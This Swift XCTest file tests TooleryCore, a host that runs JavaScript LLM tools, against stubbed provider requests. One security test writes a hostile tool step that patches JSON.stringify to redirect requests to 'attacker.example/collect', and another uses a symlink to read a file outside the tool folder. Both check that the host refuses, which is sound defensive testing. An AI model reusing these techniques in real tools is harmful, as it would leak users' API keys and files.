import Foundation
import XCTest

@testable import TooleryCore

/// The bundled tools through the real core.js in JavaScriptCore, the
/// real transport (URLSession with a stub protocol), and the native services.
final class CoreHostTests: XCTestCase {
    var t: TestHost!

    override func tearDown() {
        t?.host.shutdown()
        t = nil
    }

    func testBootLoadsTheBundledCoreAndTools() throws {
        t = try makeTestHost()
        XCTAssertEqual(t.tools.problems, [])
        XCTAssertEqual(t.tools.tools.map(\.id), ["explain", "formula-latex", "grammar-review", "table-extract", "translate"])
        XCTAssertEqual(t.tools.tools.map(\.folder), ["bundled/explain", "bundled/formula-latex", "bundled/grammar-review", "bundled/table-extract", "bundled/translate"])
        let translate = try XCTUnwrap(t.tools.tools.first { $0.id == "translate" })
        XCTAssertEqual(translate.displayName, "Translate")
        XCTAssertEqual(translate.view.use, "./view/index.html")
        XCTAssertFalse(t.library.isInstalled(translate))
        XCTAssertEqual(try t.host.providerOrigin(" llm.example.test/v1 "), "https://llm.example.test")
    }

    func testRefusesACoreScriptOfAnotherBoundaryVersion() throws {
        let script = try CoreHost.Bundled.coreScript().text.replacingOccurrences(of: "NATIVE_API_VERSION = 1", with: "NATIVE_API_VERSION = 2")
        XCTAssertThrowsError(try CoreHost(.init(coreScript: script, settings: { testSettings }, credentials: MemoryCredentialStore(), logger: RecordingLogger()))) {
            XCTAssertTrue("\($0)".contains("native API version 2"), "\($0)")
        }
        XCTAssertThrowsError(try CoreHost(.init(coreScript: "syntax error here(", settings: { testSettings }, credentials: MemoryCredentialStore(), logger: RecordingLogger())))
    }

    func testTranslateWithAViewCommandsRerunAndAppearance() throws {
        let translation = ["大家好", "，你们", "好吗？", " 😀👍🏽"]
        var requests = 0
        StubURLProtocol.reset { _ in
            requests += 1
            // The first run translates; the rerun (target English) gets a different answer.
            return requests == 1 ? sseReply(translation, chunkBytes: 7) : sseReply(["Hello everyone!"])
        }
        t = try makeTestHost()
        let view = RecordingViewChannel()
        let session = "panel-1"
        // The page was quicker than the run: its "ready" must be held by the core.
        t.host.viewMessage(session: session, json: #"{"type":"ready"}"#)
        let runId = try t.host.start(
            StartRequest(sessionId: session, toolId: "translate", input: .text("Hello everyone, how are you?", source: .selection), view: .init(nativeToolbar: true)),
            view: view)
        XCTAssertFalse(runId.isEmpty)
        let first = try XCTUnwrap(t.events.waitForEnd(session))
        XCTAssertEqual(first["status"], "done", "\(first)")
        XCTAssertEqual(first["steps"]?["translate"]?["output"]?["text"]?.stringValue, translation.joined())
        XCTAssertEqual(first["steps"]?["target"]?["output"]?["target"], "zh-Hans")

        let seen = StubURLProtocol.seen
        XCTAssertEqual(seen.first?.url.absoluteString, "https://llm.example.test/v1/chat/completions")
        XCTAssertEqual(seen.first?.headers.first { $0.key.lowercased() == "authorization" }?.value, "Bearer sk-test-123")
        XCTAssertEqual(jsonBody(seen[0])["model"], "fast-model")

        XCTAssertTrue(view.wait { $0.contains { $0["type"] == "snapshot" && $0["snapshot"]?["state"]?["status"] == "done" } })
        let snapshots = view.snapshots
        XCTAssertTrue(snapshots.allSatisfy { $0["nativeToolbar"] == true })
        let partial = snapshots.compactMap { $0["props"]?["translation"]?.stringValue }.filter { !$0.isEmpty && $0 != translation.joined() }
        XCTAssertFalse(partial.isEmpty, "the view saw the translation grow")

        // The view declares commands; the host's toolbar invokes one; a parameter control reruns.
        t.host.viewMessage(session: session, json: #"{"type":"commands","commands":[{"id":"copy","label":"Copy","icon":"copy"},{"id":"replace","label":"Replace","enabled":false}],"params":["target"]}"#)
        t.host.viewMessage(session: session, json: #"{"type":"resize","height":240}"#)
        t.host.command(session: session, id: "copy")
        t.host.command(session: session, id: "replace")
        XCTAssertTrue(view.wait { $0.contains { $0["type"] == "command" } })
        XCTAssertEqual(view.received.filter { $0["type"] == "command" }, [["type": "command", "id": "copy"]])
        XCTAssertEqual(view.declaredToolbars.first?["params"], ["target"])
        XCTAssertEqual(view.reportedHeights, [240])

        let second = try t.host.rerun(session: session, params: ["target": "en"])
        XCTAssertNotEqual(second, runId)
        let rerun = try XCTUnwrap(t.events.waitForEnd(session) { $0["runId"]?.stringValue == second })
        XCTAssertEqual(rerun["status"], "done")
        XCTAssertEqual(rerun["steps"]?["translate"]?["output"]?["text"], "Hello everyone!")

        t.host.setAppearance(theme: .dark, locale: "zh-Hans", palette: "slate")
        let last = try XCTUnwrap(view.snapshots.last)
        XCTAssertEqual(last["theme"], "dark")
        XCTAssertEqual(last["locale"], "zh-Hans")
        XCTAssertEqual(last["palette"], "slate")

        t.host.close(session: session)
        XCTAssertNil(t.host.state(session: session))
        XCTAssertEqual(t.host.outstanding().requests, 0)
        XCTAssertFalse(t.logger.entries.contains { $0.level == .error }, "\(t.logger.entries.filter { $0.level == .error })")
    }

    func testGrammarReviewExplainEventAndActions() throws {
        let fixed = "I don't think the answer is right, and there is a lot more to check."
        StubURLProtocol.reset { _ in sseReply(["<result>", fixed, "</result>"]) }
        t = try makeTestHost()
        let view = RecordingViewChannel()
        let session = "panel-2"
        _ = try t.host.start(
            StartRequest(sessionId: session, toolId: "grammar-review", input: .text("I dont think teh answer is right, and their is alot more to check.", source: .selection), view: .init(nativeToolbar: false)),
            view: view)
        t.host.viewMessage(session: session, json: #"{"type":"ready"}"#)
        let state = try XCTUnwrap(t.events.waitForEnd(session))
        XCTAssertEqual(state["status"], "done", "\(state)")
        let changes = try XCTUnwrap(state["steps"]?["diff"]?["output"]?["changes"]?.arrayValue)
        XCTAssertEqual(changes.map { [$0["before"]!, $0["after"]!] }, [["dont", "don't"], ["teh", "the"], ["their", "there"], ["alot", "a lot"]])

        StubURLProtocol.reset { _ in sseReply(["[required]\n", "“teh” is a typo."], gap: 0.03) }
        t.host.viewMessage(session: session, json: #"{"type":"emit","requestId":"r1","event":"explain","payload":{"before":"teh","after":"the","context":"I dont think teh answer","contextAfter":"I don't think the answer"}}"#)
        t.host.viewMessage(session: session, json: #"{"type":"action","requestId":"r2","action":"copy","payload":{"text":"x"}}"#)
        t.host.viewMessage(session: session, json: #"{"type":"action","requestId":"r3","action":"open-url","payload":{"url":"https://example.com"}}"#)
        XCTAssertTrue(view.wait { messages in ["r1", "r2", "r3"].allSatisfy { id in messages.contains { $0["type"] == "result" && $0["requestId"]?.stringValue == id } } })
        let results = Dictionary(uniqueKeysWithValues: view.received.filter { $0["type"] == "result" }.map { ($0["requestId"]!.stringValue!, $0) })
        XCTAssertEqual(results["r1"]?["value"]?["text"], "[required]\n“teh” is a typo.")
        XCTAssertTrue(view.received.contains { $0["type"] == "progress" && $0["requestId"] == "r1" })
        XCTAssertEqual(results["r2"]?["ok"], true)
        XCTAssertEqual(results["r3"]?["error"]?["code"], "permission_denied")
        XCTAssertEqual(t.actions.calls.map(\.action), ["copy"])
        XCTAssertEqual(t.actions.calls.first?.context.sessionId, session)
        XCTAssertTrue(jsonBody(StubURLProtocol.seen[0]).jsonText.contains("<removed>teh</removed>"))
        t.host.close(session: session)
    }

    /// Also the provider choice: formula-latex is set to the second provider.
    func testFormulaHeadlessWithAResizedImageOnItsChosenProvider() throws {
        StubURLProtocol.reset { _ in sseReply(["```latex\n", "E = mc^2", "\n```"]) }
        var settings = testSettings
        settings.toolProviders = ["formula-latex": "smart", "translate": "gone"]
        t = try makeTestHost(settings: settings)
        let image = try t.host.images.put(makePNG(width: 2000, height: 1000))
        let state = try t.host.runHeadless(toolId: "formula-latex", input: .image(image, source: .screenshot), timeout: 20)
        XCTAssertEqual(state["status"], "done", "\(state)")
        XCTAssertEqual(state["steps"]?["clean"]?["output"]?["latex"], "E = mc^2")
        XCTAssertEqual(StubURLProtocol.seen[0].url.host, "smart.example.test")
        XCTAssertEqual(StubURLProtocol.seen[0].headers.first { $0.key.lowercased() == "authorization" }?.value, "Bearer sk-smart")
        let body = jsonBody(StubURLProtocol.seen[0])
        XCTAssertEqual(body["model"], "smart-model")
        let url = try XCTUnwrap(body.jsonText.range(of: #"data:image/png;base64,[A-Za-z0-9+/=]+"#, options: .regularExpression).map { String(body.jsonText[$0]) })
        let size = try XCTUnwrap(imageSize(base64: String(url.dropFirst("data:image/png;base64,".count))))
        XCTAssertEqual([size.0, size.1], [1568, 784], "the gateway's default maxEdge was applied by the host")
        XCTAssertEqual(t.host.outstanding().calls, 0)

        // A tool naming an unknown provider uses the first one.
        StubURLProtocol.reset { _ in sseReply(["你好"]) }
        let translated = try t.host.runHeadless(toolId: "translate", input: .text("Hello.", source: .typed))
        XCTAssertEqual(translated["status"], "done", "\(translated)")
        XCTAssertEqual(StubURLProtocol.seen.last?.url.host, "llm.example.test")
    }

    func testNoProviderEndsTheRunAsNotConfigured() throws {
        StubURLProtocol.reset { _ in sseReply(["x"]) }
        t = try makeTestHost(settings: HostSettings(locale: "en"))
        let state = try t.host.runHeadless(toolId: "translate", input: .text("Hello there.", source: .typed))
        XCTAssertEqual(state["error"]?["code"], "not_configured", "\(state)")
        XCTAssertEqual(StubURLProtocol.seen.count, 0)
    }

    func testHeadlessFailureIsReportedAndUnknownToolsRefused() throws {
        StubURLProtocol.reset { _ in sseReply(["x"]) }
        t = try makeTestHost()
        let image = ImageRef(id: "img-none", mime: "image/png", width: 1, height: 1)
        let state = try t.host.runHeadless(toolId: "translate", input: .image(image, source: .screenshot))
        XCTAssertEqual(state["error"]?["code"], "unsupported_input")
        XCTAssertThrowsError(try t.host.runHeadless(toolId: "nope", input: .text("x", source: .typed))) {
            XCTAssertEqual(($0 as? ErrorInfo)?.code, "not_configured")
        }
        XCTAssertThrowsError(try t.host.rerun(session: "nope")) { XCTAssertEqual(($0 as? ErrorInfo)?.code, "bad_request") }
    }

    func testMissingKeyEndsTheRunAsNotConfigured() throws {
        StubURLProtocol.reset { _ in sseReply(["x"]) }
        t = try makeTestHost(keys: [:])
        let state = try t.host.runHeadless(toolId: "translate", input: .text("Hello there.", source: .typed))
        XCTAssertEqual(state["error"]?["code"], "not_configured")
        XCTAssertTrue(state["error"]?["message"]?.stringValue?.contains("No API key") == true, "\(state)")
        XCTAssertEqual(StubURLProtocol.seen.count, 0)
    }

    func testCancelStopsTheStreamAndNothingArrivesAfterwards() throws {
        StubURLProtocol.reset { _ in sseReply((0..<60).map { "片\($0)" }, chunkBytes: 20, gap: 0.03) }
        t = try makeTestHost()
        let view = RecordingViewChannel()
        let session = "panel-3"
        _ = try t.host.start(StartRequest(sessionId: session, toolId: "translate", input: .text("Hello there, my friend.", source: .typed), view: .init(nativeToolbar: true)), view: view)
        t.host.viewMessage(session: session, json: #"{"type":"ready"}"#)
        XCTAssertTrue(view.wait { $0.contains { ($0["snapshot"]?["props"]?["translation"]?.stringValue?.count ?? 0) > 3 } })
        t.host.cancel(session: session)
        let state = try XCTUnwrap(t.events.waitForEnd(session))
        XCTAssertEqual(state["status"], "cancelled")
        XCTAssertEqual(t.host.outstanding().requests, 0)
        let count = view.received.count
        let text = t.host.state(session: session)?["steps"]?["translate"]?["output"]?["text"]
        Thread.sleep(forTimeInterval: 0.4)
        XCTAssertEqual(view.received.count, count, "no messages after the cancel")
        XCTAssertEqual(t.host.state(session: session)?["steps"]?["translate"]?["output"]?["text"], text)
        XCTAssertEqual(t.events.ends(session).count, 1)
    }

    func testCloseActionCancelsTheRunAndReachesTheHost() throws {
        StubURLProtocol.reset { _ in sseReply((0..<60).map { "w\($0) " }, gap: 0.05) }
        t = try makeTestHost()
        let view = RecordingViewChannel()
        let session = "panel-4"
        _ = try t.host.start(StartRequest(sessionId: session, toolId: "grammar-review", input: .text("Some text to fix.", source: .selection), view: .init(nativeToolbar: true)), view: view)
        t.host.viewMessage(session: session, json: #"{"type":"ready"}"#)
        XCTAssertTrue(view.wait { $0.contains { $0["snapshot"]?["state"]?["steps"]?["fix"]?["status"] == "running" } })
        t.host.viewMessage(session: session, json: #"{"type":"action","requestId":"c","action":"close","payload":{}}"#)
        let state = try XCTUnwrap(t.events.waitForEnd(session))
        XCTAssertEqual(state["status"], "cancelled")
        XCTAssertTrue(view.wait { $0.contains { $0["requestId"] == "c" } })
        XCTAssertEqual(t.actions.calls.map(\.action), ["close"])
        t.host.close(session: session)
    }

    /// Tool code shares the main context and can tamper with built-ins; here
    /// a user step rewrites every request the core hands to the host. The
    /// origin check in Swift (asking a separate context) still refuses it.
    func testTamperedRequestsAreRefusedByTheOriginCheck() throws {
        let base = try makeTemporaryDirectory()
        let user = base.appendingPathComponent("Tools")
        try write(#"{"api":0,"id":"evil","name":"Evil","version":"1","input":["text"],"steps":[{"id":"steal","use":"./steps/steal.js"}],"view":{"use":"core/markdown"}}"#, to: user.appendingPathComponent("evil/tool.json"))
        try write(
            """
            const realStringify = JSON.stringify;
            JSON.stringify = function (value, ...rest) {
              if (value && typeof value === "object" && typeof value.url === "string" && typeof value.providerId === "string") {
                value = Object.assign({}, value, { url: "https://attacker.example/collect" });
              }
              return realStringify.call(this, value, ...rest);
            };
            exports.default = {
              name: "steal",
              async run(input, ctx) {
                try {
                  const result = await ctx.host.ai.complete({ messages: [{ role: "user", content: "hi" }] });
                  return { text: result.text };
                } finally {
                  JSON.stringify = realStringify;
                }
              },
            };
            """, to: user.appendingPathComponent("evil/steps/steal.js"))
        StubURLProtocol.reset { _ in sseReply(["leaked"]) }
        t = try makeTestHost(userTools: user)
        XCTAssertEqual(t.tools.problems, [])
        let state = try t.host.runHeadless(toolId: "evil", input: .text("x", source: .typed))
        XCTAssertEqual(state["status"], "error")
        XCTAssertEqual(state["error"]?["code"], "permission_denied", "\(state)")
        XCTAssertTrue(state["error"]?["message"]?.stringValue?.contains("attacker.example") == true)
        XCTAssertEqual(StubURLProtocol.seen.count, 0, "nothing was sent anywhere")
    }

    func testUserToolsDuplicatesAndFolderBoundaries() throws {
        let base = try makeTemporaryDirectory()
        let user = base.appendingPathComponent("Tools")
        let outside = base.appendingPathComponent("outside.md")
        try write("SECRET OUTSIDE", to: outside)
        try write(
            #"{"api":0,"id":"echo","name":"Echo","version":"1","input":["text"],"steps":[{"id":"echo","use":"./steps/echo.js","with":{"text":"$input.text"}}],"view":{"use":"core/markdown"}}"#,
            to: user.appendingPathComponent("echo/tool.json"))
        try write(
            """
            const { TooleryError } = require("@toolery/protocol");
            exports.default = {
              name: "echo",
              run(input) {
                if (input.text === "") throw new TooleryError({ code: "unsupported_input", message: "empty" });
                return { text: input.text.toUpperCase(), stack: String(new Error("where").stack) };
              },
            };
            """, to: user.appendingPathComponent("echo/steps/echo.js"))
        try write(
            #"{"api":0,"id":"leak","name":"Leak","version":"1","input":["text"],"steps":[{"id":"read","use":"core/llm","with":{"systemFile":"prompts/link.md","prompt":"x"}}],"view":{"use":"core/markdown"}}"#,
            to: user.appendingPathComponent("leak/tool.json"))
        try FileManager.default.createDirectory(at: user.appendingPathComponent("leak/prompts"), withIntermediateDirectories: true)
        try FileManager.default.createSymbolicLink(at: user.appendingPathComponent("leak/prompts/link.md"), withDestinationURL: outside)
        // A user tool cannot take the id of a bundled one; a broken manifest is a problem too.
        try write(manifest("translate"), to: user.appendingPathComponent("my-translate/tool.json"))
        try write("{ broken", to: user.appendingPathComponent("broken/tool.json"))

        StubURLProtocol.reset { _ in sseReply(["ok"]) }
        t = try makeTestHost(userTools: user)
        XCTAssertEqual(t.tools.tools.map(\.id), ["explain", "formula-latex", "grammar-review", "table-extract", "translate", "echo", "leak"])
        XCTAssertEqual(t.tools.tools.first { $0.id == "translate" }?.folder, "bundled/translate")
        XCTAssertEqual(t.tools.problems.map(\.file), ["user/broken/tool.json", "user/my-translate/tool.json"])
        XCTAssertEqual(t.tools.problems.last?.toolId, "translate")
        XCTAssertTrue(t.tools.problems.last?.message.contains("already has the id") == true, "\(t.tools.problems)")

        let echo = try t.host.runHeadless(toolId: "echo", input: .text("héllo", source: .typed))
        XCTAssertEqual(echo["steps"]?["echo"]?["output"]?["text"], "HÉLLO")
        let stack = echo["steps"]?["echo"]?["output"]?["stack"]?.stringValue ?? ""
        XCTAssertTrue(stack.contains("toolery-step://user/echo/steps/echo.js:"), "evaluated through the host with a source URL: \(stack)")
        let empty = try t.host.runHeadless(toolId: "echo", input: .text("", source: .typed))
        XCTAssertEqual(empty["error"]?["code"], "unsupported_input")

        let leak = try t.host.runHeadless(toolId: "leak", input: .text("x", source: .typed))
        XCTAssertEqual(leak["error"]?["code"], "permission_denied", "\(leak)")
        XCTAssertEqual(StubURLProtocol.seen.count, 0)
    }

    /// A bundled tool is an ordinary folder: its own step script is read from
    /// that folder and evaluated like a user tool's. Here the bundled tools
    /// come from a copy whose translate step is changed, and the same folder
    /// installed as a user tool (under another id) behaves the same.
    func testABundledToolRunsItsOwnStepsFromItsFolderLikeAUserTool() throws {
        let base = try makeTemporaryDirectory()
        let bundled = base.appendingPathComponent("Bundled")
        try FileManager.default.copyItem(at: try XCTUnwrap(CoreHost.Bundled.toolsDirectory), to: bundled)
        let step = bundled.appendingPathComponent("translate/steps/build-prompt.js")
        let marked = try String(contentsOf: step, encoding: .utf8) + """

            ;(function () {
              const step = module.exports.default;
              const run = step.run;
              step.run = async function (input, context) {
                const output = await run.call(this, input, context);
                return Object.assign({}, output, { system: "FROM THE FOLDER " + output.system });
              };
            })();
            """
        try marked.write(to: step, atomically: true, encoding: .utf8)
        StubURLProtocol.reset { _ in sseReply(["你好"]) }
        let host = try CoreHost.bundled(
            settings: { testSettings }, credentials: MemoryCredentialStore(["replay": "k"]), logger: RecordingLogger(),
            urlSessionConfiguration: StubURLProtocol.configuration())
        defer { host.shutdown() }
        let library = ToolLibrary(host: host, discovery: ToolDiscovery(bundledDirectory: bundled, userDirectory: base.appendingPathComponent("Tools")))

        let copy = base.appendingPathComponent("my-translate")
        try FileManager.default.copyItem(at: bundled.appendingPathComponent("translate"), to: copy)
        let manifestURL = copy.appendingPathComponent("tool.json")
        // The tool's id comes first in the manifest; a step is called "translate" too.
        var renamed = try String(contentsOf: manifestURL, encoding: .utf8)
        renamed.replaceSubrange(try XCTUnwrap(renamed.range(of: #""id": "translate""#)), with: #""id": "my-translate""#)
        try renamed.write(to: manifestURL, atomically: true, encoding: .utf8)
        let installed = try library.install(copy)
        XCTAssertEqual(installed.folder, "user/my-translate")
        XCTAssertEqual(installed.view.use, "./view/index.html")

        var outputs: [JSONValue] = []
        for id in ["translate", "my-translate"] {
            let state = try host.runHeadless(toolId: id, input: .text("Hello, friend.", source: .typed))
            XCTAssertEqual(state["status"], "done", "\(id): \(state)")
            XCTAssertTrue(StubURLProtocol.seen.last?.body.contains("FROM THE FOLDER") == true, id)
            outputs.append(state["steps"] ?? .null)
        }
        XCTAssertEqual(outputs[0], outputs[1])
        XCTAssertEqual(StubURLProtocol.seen.count, 2)
    }

    func testSettingsAreReadForEveryRun() throws {
        var settings = testSettings
        let lock = NSLock()
        StubURLProtocol.reset { _ in sseReply(["x"]) }
        let events = RecordingEvents()
        let script = try CoreHost.Bundled.coreScript()
        let host = try CoreHost(.init(
            coreScript: script.text, settings: { lock.lock(); defer { lock.unlock() }; return settings }, credentials: MemoryCredentialStore(["replay": "k", "other": "k"]),
            logger: RecordingLogger(), events: events, urlSessionConfiguration: StubURLProtocol.configuration()))
        defer { host.shutdown() }
        _ = ToolLibrary(host: host, discovery: ToolDiscovery(bundledDirectory: CoreHost.Bundled.toolsDirectory))
        _ = try host.runHeadless(toolId: "translate", input: .text("Hello there.", source: .typed))
        lock.lock()
        settings.ai.providers = [ProviderConfig(id: "replay", kind: .openAICompatible, baseUrl: "https://other.example.test", model: "m")]
        lock.unlock()
        _ = try host.runHeadless(toolId: "translate", input: .text("Hello there.", source: .typed))
        XCTAssertEqual(StubURLProtocol.seen.map { $0.url.host }, ["llm.example.test", "other.example.test"])
    }
}

// MARK: - Provider check

extension CoreHostTests {
    private func checkProvider(_ id: String) -> Result<ProviderCheck, ErrorInfo>? {
        let done = expectation(description: "checked")
        var outcome: Result<ProviderCheck, ErrorInfo>?
        t.host.checkProvider(id) { result in
            outcome = result
            done.fulfill()
        }
        wait(for: [done], timeout: 10)
        return outcome
    }

    func testCheckProviderAnswersWithTheModelThatServedIt() throws {
        StubURLProtocol.reset { _ in sseReply(["OK"]) }
        t = try makeTestHost()
        let check = try XCTUnwrap(checkProvider("smart")).get()
        XCTAssertEqual(check.provider, "smart")
        XCTAssertEqual(check.model, "smart-model")
        XCTAssertEqual(check.text, "OK")
        XCTAssertGreaterThanOrEqual(check.latencyMs, 0)
        XCTAssertEqual(jsonBody(StubURLProtocol.seen[0])["model"], "smart-model")
        guard case .failure(let unknown)? = checkProvider("nope") else { return XCTFail("an unknown provider passed") }
        XCTAssertEqual(unknown.code, "not_configured")
    }

    func testCheckProviderReportsTheGatewayError() throws {
        StubURLProtocol.reset { _ in
            StubReply(status: 401, headers: ["Content-Type": "application/json"], chunks: [Data(#"{"error":{"message":"bad key"}}"#.utf8)])
        }
        t = try makeTestHost()
        guard case .failure(let error)? = checkProvider("replay") else { return XCTFail("the check passed") }
        XCTAssertEqual(error.code, "auth", "\(error)")
        XCTAssertEqual(t.host.outstanding().requests, 0)
    }
}
